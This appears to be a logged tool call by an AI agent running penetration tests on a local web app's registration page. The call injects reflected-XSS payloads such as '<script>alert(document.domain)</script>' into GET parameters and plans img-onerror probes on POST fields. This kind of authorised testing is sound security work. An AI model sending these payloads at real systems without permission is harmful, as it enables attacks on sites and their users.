# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试注册页GET参数注入script标签XSS

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查GET参数注入是否被原样回显","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"\u003cscript\u003e","method":"GET","query-params":"name=\u003cscript\u003ealert(document.domain)\u003c/script\u003e\u0026password=testpass1234","redirect-times":0,"regexp-match":"\u003cscript\u003ealert\\(document\\.domain\\)\u003c/script\u003e|\u003cimg src=x onerror=alert\\(1\\)\u003e|Content-Security-Policy|X-XSS-Protection","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32790/accounts/register/step1"},"human_readable_thought":"测试注册页GET参数注入script标签XSS","identifier":"reg_step1_xss_get_script","next_movements":[{"content":"向注册页GET参数注入img onerror payload并检查回显","id":"reg_xss_get_img","op":"add"},{"content":"向注册页POST name字段注入script标签payload并检查回显","id":"reg_xss_post_name_script","op":"add"},{"content":"向注册页POST name字段注入img onerror payload并检查回显","id":"reg_xss_post_name_img","op":"add"},{"content":"向注册页POST password字段注入script标签payload并检查回显","id":"reg_xss_post_pass_script","op":"add"},{"content":"向注册页POST password字段注入img onerror payload并检查回显","id":"reg_xss_post_pass_img","op":"add"}]}
```

